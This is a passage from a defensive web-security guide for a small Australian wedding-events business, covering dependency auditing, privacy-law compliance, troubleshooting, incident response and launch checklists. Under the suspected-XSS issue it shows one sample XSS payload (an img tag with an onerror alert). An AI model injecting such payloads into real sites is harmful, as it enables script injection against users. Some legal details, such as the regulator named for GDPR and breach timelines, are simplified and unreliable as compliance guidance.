10.  Server-Side Request Forgery (SSRF)  LOW              🟢 Minor
      ├─ Backend makes requests to        (Less likely in
      │  attacker-controlled URLs         SPA architecture)
      └─ Solution: Validate all URLs
```

**For The Wool & Willow's Priority Actions:**

```
🔴 CRITICAL (Do First)
├─ Broken Access Control: Validate users can only see their own data
├─ Insecure Design: Use Auth0 correctly, never build custom auth
└─ Security Misconfiguration: Set headers, configure CORS properly

🟠 IMPORTANT (Do Soon)
├─ Vulnerable Components: Run npm audit regularly
├─ Authentication: Enforce strong passwords (Auth0 does this)
└─ Logging: Monitor failed login attempts

🟢 NICE TO HAVE (Monitor)
├─ SSRF: Less relevant for SPA, but validate backend requests
└─ Keep updated: Review OWASP Top 10 yearly
```

---

## Core Concept 11: Third-Party Dependency Security

### The Supply Chain Risk

Your React app doesn't just include your code. It pulls in hundreds of dependencies:

```
thewoolandwillow-app
├── react (18.2.0)
├── react-dom (18.2.0)
├── auth0-react (2.1.0)
│   ├── @auth0/auth0-spa-js
│   │   ├── jose (multiple versions)
│   │   └── ...
│   └── ...
├── formspree-react (custom or fetch)
├── axios
│   ├── follow-redirects
│   └── ...
└── ... hundreds more

Total: You directly depend on ~30 packages
       But you transitively depend on ~500 packages
```

Each dependency is a potential security weak point. If a package is compromised, your app is compromised.

### Identifying Vulnerabilities: npm audit

Run this regularly:

```bash
npm audit

# Output example:
# found 3 vulnerabilities in 542 packages
#
# ┌───────────────────────┐
# │ High Severity         │
# ├───────────────────────┤
# │ Regular Expression    │
# │ Denial of Service     │
# │ in package: lodash    │
# │ Affected versions: <4.17.21
# │ Fix: upgrade to 4.17.21 or later
# └───────────────────────┘
```

**Process:**

```
1. npm audit
   ↓
2. Review vulnerabilities
   ├─ Critical / High → Fix immediately
   ├─ Medium → Fix soon
   └─ Low → Monitor
   ↓
3. npm audit fix
   ↓
4. npm update [package]
   ↓
5. Test thoroughly (audits can break dependencies)
   ↓
6. Deploy
```

### Automated Updates: Dependabot

Dependabot (built into GitHub) automatically checks for updates and creates pull requests:

```
GitHub receives notification: "lodash has a critical update"
       ↓
Dependabot creates PR: "Bump lodash from 4.17.20 to 4.17.21"
       ↓
Your CI/CD runs tests on the PR
       ↓
If tests pass: ✅ PR is safe to merge
If tests fail: ❌ Update may break something
       ↓
You review and merge
       ↓
Update is deployed
```

**Setup for The Wool & Willow:**

1. Go to GitHub repo → Settings → Code security and analysis
2. Enable "Dependabot alerts" (detects vulnerabilities)
3. Enable "Dependabot security updates" (auto-creates PRs)
4. Enable "Dependabot version updates" (keeps dependencies current)

### Supply Chain Attack Prevention

Beyond npm audit:

```
Precaution                          How It Works
──────────────────────────────────────────────────────────────
Verify package sources              ✅ Install from npm (official)
                                    ❌ Don't use sketchy npm mirrors

Check maintainers                   ✅ Research who maintains packages
                                    ✅ Look for active community
                                    ❌ Avoid 1-person, unmaintained packages

Use package integrity               npm verify package checksums
                                    (npm does this by default)

Scan for malicious code             npm audit
                                    npm sbom (Software Bill of Materials)

Lock dependencies                   ✅ Use package-lock.json
                                    (Ensures reproducible installs)
                                    ✅ Commit to version control

Review major updates                Don't auto-merge Dependabot PRs
                                    Review changelog before merging
```

---

## Core Concept 12: Privacy and Data Protection

### Why This Matters for The Wool & Willow

Your contact form and client portal collect personal information:
- Names, email addresses, phone numbers
- Event dates (may reveal personal events)
- Preferences (dietary restrictions, religious practices)
- Payment information (eventually)

In Australia, you're required to comply with the **Australian Privacy Act** (1988). In Europe, customers' data is protected by **GDPR**.

### Key Privacy Principles

```
Principle              What It Means                 Your Action
─────────────────────────────────────────────────────────────
Collection Limitation Collect only what you need   ✅ Contact form asks
                      for a business purpose       only necessary fields

Use Limitation        Use data only for            ✅ Don't sell customer
                      stated purpose               data to third parties

Transparency          Tell customers how          ✅ Privacy policy
                      you use their data           explains data handling

Access & Correction   Customers can view          🔲 Implement data
                      and correct their data      export endpoint

Data Security         Protect data from theft     ✅ HTTPS, Auth0,
                      and unauthorized access     secure storage

Retention Limits      Don't keep data longer      ✅ Delete old bookings
                      than necessary              after business need ends
```

### Privacy by Design: Contact Form Example

Your Formspree contact form should:

```
1. Clear Privacy Notice
   ├─ "We collect your name, email, phone for inquiry purposes"
   ├─ "We store this for 2 years for business records"
   └─ "We will not share with third parties except as required"

2. Minimal Data Collection
   ├─ Name (required for response)
   ├─ Email (required for response)
   ├─ Message (required)
   └─ Phone (optional, not required)
   └─ DON'T ask for: SSN, driver's license, medical info

3. Data Protection
   ├─ Formspree stores data encrypted
   ├─ Only you can access submissions
   ├─ No third-party tracking on form

4. Data Deletion
   ├─ Formspree allows you to delete submissions
   ├─ You have a process to delete old data
```

### Client Portal: Privacy Considerations

When you build the Auth0 client portal:

```
Before Portal Launch          After Customers Log In
──────────────────────────────────────────────────────

✅ Privacy Policy             ✅ Customers can update info
├─ What data you collect      ├─ Edit name, email, phone
├─ How you use it             └─ See their booking details
├─ How long you keep it
└─ How to contact you         ✅ Data access exports
                              ├─ Download their data
✅ User Consent               │  in machine-readable format
├─ Explicit checkbox          └─ (Required by privacy laws)
└─ For data processing
                              ✅ Account deletion
✅ Data Security              ├─ Customer requests account
├─ Explain HTTPS              │  deletion
├─ Mention Auth0 security     ├─ You have 30 days to comply
└─ Note tokens are protected  └─ All data is permanently
                                 deleted

✅ Third-Party Integrations   ✅ Breach Notification Plan
├─ List: Auth0, Formspree     ├─ If customer data is breached
├─ Explain what data they     ├─ Notify customers within 30 days
│  access                     └─ Explain what happened
└─ Link to their privacy          and what they should do
   policies
```

### GDPR for EU Customers

If your website is accessible to EU customers, GDPR applies:

```
GDPR Requirement              Your Implementation
──────────────────────────────────────────────────────────────
Right to Access              Build feature: "Download my data"
                              Customer can export all info

Right to Erasure              Build feature: "Delete my account"
                              Customer can request deletion
                              You delete within 30 days

Right to Data Portability     Data export in standard format
                              (JSON or CSV)

Consent Management            Explicit opt-in for newsletters
                              Not just checkboxes checked by default

Data Protection Officer       For high-risk processing
                              Consider appointing DPO

Privacy by Design             Collect minimal data
                              Encrypt in transit/at rest

Breach Notification           Notify ICO (UK) within 72 hours
                              Notify customers if high risk
```

### Australian Privacy Act Basics

```
Australian Privacy Principle          Your Compliance Approach
──────────────────────────────────────────────────────────────
APP 1: Open and transparent            Privacy policy on website
       management of personal info     Clear consent process

APP 2: Anonymity and pseudonymity      Optional: anonymous contact

APP 3: Collection of solicited         Don't collect unnecessary info
       personal information             (e.g., "favorite color")

APP 5: Notification of collection      Tell customers when collecting
       (if not collected from them)    (e.g., referring another couple)

APP 6: Use or disclosure               Use data only for stated purpose
                                        Don't sell to marketers

APP 11: Security                       HTTPS, Auth0, secure storage
                                        Encryption in transit/at rest

APP 12: Access and correction           Customers can request their data
                                        Customers can request corrections

APP 13: Correction of inaccurate       Implement data correction flow
        information
```

---

## Troubleshooting: What to Do If Things Go Wrong

### Issue 1: "Your connection is not private" / SSL Certificate Error

**Symptoms:**
```
Customer tries to visit thewoolandwillow.com.au
↓
Browser shows: "Your connection is not private"
or "Certificate Expired"
or "Certificate Not Trusted"
```

**Diagnosis & Fix:**

| Symptom | Cause | Fix |
|---------|-------|-----|
| "Certificate Expired" | Cert renewal failed | Check Azure App Service SSL certificate status. Manually renew if needed. |
| "Certificate Not Trusted" | Domain verification failed | Verify DNS records point to Azure. Check Azure custom domain verification status. |
| "NET::ERR_CERT_AUTHORITY_INVALID" | Self-signed or wrong issuer | Ensure Azure provisioned Let's Encrypt cert, not self-signed. Check certificate settings. |
| Only happens on some browsers | Certificate chain incomplete | Azure should provide complete chain. Contact Azure support if persists. |

**Prevention:**
```
✅ Use Azure's automatic certificate renewal (default)
✅ Monitor Azure portal monthly (visual cert status)
✅ Set up email alerts: Certificate expires in 30 days → notification
✅ Test: Visit https://thewoolandwillow.com.au monthly
✅ Use SSL Labs: https://www.ssllabs.com/ssltest/
  (Tests your certificate setup and gives grade)
```

### Issue 2: CORS Error in Browser Console

**Symptom:**
```
JavaScript console error:
"Access to XMLHttpRequest at 'https://api.formspree.io'
from origin 'https://thewoolandwillow.com.au'
has been blocked by CORS policy"
```

**Diagnosis:**

The origin (your React app) is making a request to a different origin (Formspree API), and the remote server didn't allow it.

**Fix Process:**

```
1. Check the error message for the API endpoint
   (In this case: api.formspree.io)

2. Log into that service's dashboard
   (Formspree dashboard)

3. Find CORS or domain whitelist settings

4. Add your domain: https://thewoolandwillow.com.au

5. Refresh browser and retry

6. If still blocked, check response headers:
   Response should include:
   Access-Control-Allow-Origin: https://thewoolandwillow.com.au

   If it includes *:
   Access-Control-Allow-Origin: *
   It should be allowed (less secure but permissive)
```

**Common Services & How to Fix CORS:**

| Service | How to Configure CORS |
|---------|----------------------|
| **Formspree** | https://formspree.io/forms/YOUR_FORM_ID/settings (Domain Whitelist) |
| **Auth0** | Auth0 Dashboard → Applications → Your App → Allowed Origins |
| **Your Backend** | If you build one, see Express example above |

### Issue 3: Token Expired / 401 Unauthorized

**Symptom:**
```
Customer logs in successfully
↓
Works for a bit
↓
API call returns: 401 Unauthorized
or
Auth0 shows: "Token has expired"
```

**What Happened:**

JWTs have expiration times (usually 1 hour for access tokens). After expiration, the token is no longer valid.

**Fix (Automatic):**

If you've implemented refresh tokens correctly:

```
1. React app detects 401 error
2. React app uses refresh_token to get new access_token
3. React app retries original request
4. Request succeeds ✅

User doesn't see anything—happens behind the scenes
```

**If Refresh Token Also Expired:**

```
1. User is logged out
2. User sees: "Session expired, please log in again"
3. User clicks login
4. Redirected to Auth0
5. User logs in again
6. New tokens issued, user back in portal
```

**Prevention:**
```
✅ Ensure refresh tokens are configured in Auth0
✅ Set reasonable token expiration (1 hour for access, 7 days for refresh)
✅ Implement automatic refresh in React before expiration
✅ Gracefully handle 401: redirect to login or silently refresh
```

### Issue 4: Security Header Configuration Issues

**Symptom:**
```
Some resources don't load:
- Styles from fonts.googleapis.com don't apply
- Auth0 login doesn't render
- Contact form can't submit to Formspree

Browser console shows:
"Refused to load [resource] because
it violates the Content-Security-Policy"
```

**Diagnosis:**

Your CSP header is too restrictive. It's blocking resources you actually need.

**Fix:**

```
1. Look at the console error
   "Refused to load the font [...] from 'fonts.googleapis.com'"

2. Note the domain and resource type (font, script, style, etc)

3. Add to your CSP header:
   style-src 'self' fonts.googleapis.com
   (or font-src, script-src, img-src, etc. depending on resource)

4. Redeploy

5. Refresh browser and verify resource loads

6. Repeat for each blocked resource
```

**Testing CSP Safely:**

```
1. Deploy with Content-Security-Policy-Report-Only header
   (Doesn't actually block, just reports violations)

2. Monitor CSP violation reports:
   Azure Monitor → Logs
   Search for CSP report events

3. Once no violations reported, switch to actual CSP header

4. Deploy and monitor
```

### Issue 5: XSS Attack Suspected

**Symptom:**
```
Strange behavior on your site:
- Unexpected pop-ups
- Redirects to other sites
- Page looks different
- Customers reporting suspicious emails

Or you find JavaScript in user input field:
<img src=x onerror="alert('hacked')">
```

**Immediate Actions:**

```
1. Stop the bleeding
   ├─ If via form input: Review database for malicious content
   ├─ If in content: Audit who has write access to that content
   └─ If in dependency: npm audit for vulnerabilities

2. Identify the vector
   ├─ Review browser console for errors
   ├─ Check Azure security logs for unusual requests
   ├─ Review Auth0 logs for unauthorized access
   └─ Check database for suspicious entries

3. Contain
   ├─ If user input caused it: Sanitize that content immediately
   ├─ If dependency: Update package version
   ├─ If attacker accessed backend: Rotate credentials
   └─ If tokens compromised: Rotate tokens

4. Fix
   ├─ Deploy code fix
   ├─ Add CSP header (prevents future inline scripts)
   ├─ Add security headers
   └─ Review code for dangerouslySetInnerHTML
```

**Prevention Reminders:**
```
✅ Never use dangerouslySetInnerHTML with user input
✅ React JSX escaping is your default (trust it)
✅ Set Content-Security-Policy header
✅ Run npm audit regularly
✅ Review user input handling code
✅ Don't trust data from URL parameters or local storage
```

### Issue 6: Suspected Data Breach

**Symptom:**
```
- Customer reports their booking info on another site
- Hacker publishes your customer data
- You discover unauthorized database access in logs
- Auth0 alerts you of suspicious login attempts
```

**Incident Response Plan:**

```
Hour 0-1: Assess & Secure
├─ Disable compromised accounts
├─ Check Azure audit logs
├─ Check Auth0 logs for unauthorized access
├─ Check database audit logs
├─ Identify what data was accessed
└─ Take website offline if still being exploited

Hour 1-4: Notify & Investigate
├─ Contact affected customers ASAP
│  (Required by Australian Privacy Act + GDPR)
├─ Offer credit monitoring if needed
├─ Explain what was accessed
├─ Provide steps customers should take
├─ Publish incident statement on website
├─ Notify authorities if required (Privacy Commissioner)
└─ Engage cybersecurity firm for forensics

Day 1-3: Remediate
├─ Deploy security fixes
├─ Rotate all credentials/tokens
├─ Patch vulnerabilities identified
├─ Review access controls
├─ Add monitoring/logging
├─ Update security headers
└─ Run full security audit

Week 1: Review & Improve
├─ Document incident timeline
├─ Identify root cause
├─ Update security training
├─ Implement new controls
├─ Test disaster recovery
└─ Update incident response plan
```

**Legal Obligations:**
```
Australian Privacy Act:
└─ Notify Privacy Commissioner if serious breach
   (Risk of serious harm to individuals)

GDPR (If EU customers affected):
├─ Notify relevant authority within 72 hours
├─ Notify individuals without undue delay
└─ Document breach details

Recommendation:
├─ Consult privacy lawyer immediately
├─ Document all actions taken
├─ Keep detailed records
└─ Consider cyber liability insurance
```

---

## Security Checklist for Launch

Before your client portal goes live, ensure:

### Pre-Launch Checklist

```
HTTPS & Certificates
☐ HTTPS enabled on custom domain
☐ Certificate auto-renewal configured in Azure
☐ Certificate chain is valid (verify with SSL Labs)
☐ Certificate covers all used domains and subdomains

Authentication
☐ Auth0 configured with correct redirect URLs
☐ Auth0 login tested in all browsers
☐ Tokens stored in httpOnly cookies (not localStorage)
☐ Refresh token mechanism implemented
☐ Logout clears all tokens/cookies

Authorization
☐ Users can only see their own data
☐ Couples can't access other couples' bookings
☐ Venue manager role has appropriate permissions
☐ Audit logs track who accessed what data

Security Headers
☐ Strict-Transport-Security configured
☐ X-Content-Type-Options: nosniff set
☐ X-Frame-Options: DENY set
☐ Content-Security-Policy configured
☐ Referrer-Policy configured

CORS & APIs
☐ CORS headers configured on all APIs
☐ Only your domain is whitelisted
☐ Formspree domain whitelist includes your domain
☐ Auth0 allowed origins include your domain

Data Protection
☐ Privacy policy published and linked
☐ GDPR consent implemented (if applicable)
☐ Australian Privacy Act compliant
☐ Data export functionality (for GDPR/Privacy Act)
☐ Account deletion functionality implemented

Dependencies
☐ npm audit run, no critical issues
☐ npm audit fix applied
☐ package-lock.json committed
☐ Dependabot enabled on GitHub

Logging & Monitoring
☐ Azure Monitor collecting logs
☐ Auth0 logs accessible and monitored
☐ Security alerts configured
☐ Incident response plan documented

Testing
☐ XSS testing (malicious input in forms)
☐ CORS testing (cross-origin requests)
☐ Authentication testing (login/logout/refresh)
☐ Authorization testing (access control)
☐ SSL Labs: A+ grade
☐ OWASP Top 10 review completed
```

### Post-Launch Monitoring

```
Daily
├─ Check Azure portal for alerts
├─ Review Auth0 logs for failures
└─ Monitor form submissions for suspicious input

Weekly
├─ npm audit (check for new vulnerabilities)
├─ Review security logs in Azure
├─ Check for failed login attempts
└─ Test HTTPS functionality

Monthly
├─ SSL Labs test: Verify certificate and config
├─ Review security headers
├─ Check Dependabot PRs and merge updates
├─ Audit user access (who has active accounts)
└─ Test incident response plan

Quarterly
├─ OWASP Top 10 review
├─ Penetration testing (consider hiring firm)
├─ Update privacy policy if needed
├─ Review access logs for unusual patterns
└─ Update disaster recovery procedures
```

---

## Final Thoughts

Web security for The Wool & Willow isn't about being paranoid—it's about being professional. Your customers are trusting you with their special day details. Security is how you honor that trust.

You've delegated much of the complexity to specialists:
- **Azure** handles infrastructure security
- **Auth0** handles authentication
- **Formspree** handles form security

Your job is to:
1. Configure these services correctly
2. Understand the core concepts (you've just done that)
3. Monitor for issues
4. Keep dependencies updated
5. Follow the checklists

Security is not a one-time project—it's an ongoing practice. As your business grows and you add features (payments, advanced booking management, video consultations), revisit these concepts and add new security measures accordingly.

Most importantly: if something seems off or you're unsure, ask for help. There's no shame in consulting a security expert—it's a sign of taking your customers' data seriously.

---

## References & Further Reading

- **OWASP**: https://owasp.org/ (Comprehensive security resources)
- **OWASP Top 10**: https://owasp.org/Top10/ (Annual security risk list)
- **Content Security Policy**: https://content-security-policy.com/ (CSP reference)
- **MDN Web Security**: https://developer.mozilla.org/en-US/docs/Web/Security (Mozilla's excellent guides)
- **Auth0 Documentation**: https://auth0.com/docs/ (OAuth2 and authentication)
- **Azure Security**: https://learn.microsoft.com/en-us/azure/security/ (Azure-specific security)
- **Let's Encrypt**: https://letsencrypt.org/ (Free SSL certificates)
- **Australian Privacy Principles**: https://www.oaic.gov.au/privacy/ (Privacy Commissioner's guide)
- **GDPR Official**: https://gdpr-info.eu/ (General Data Protection Regulation text)
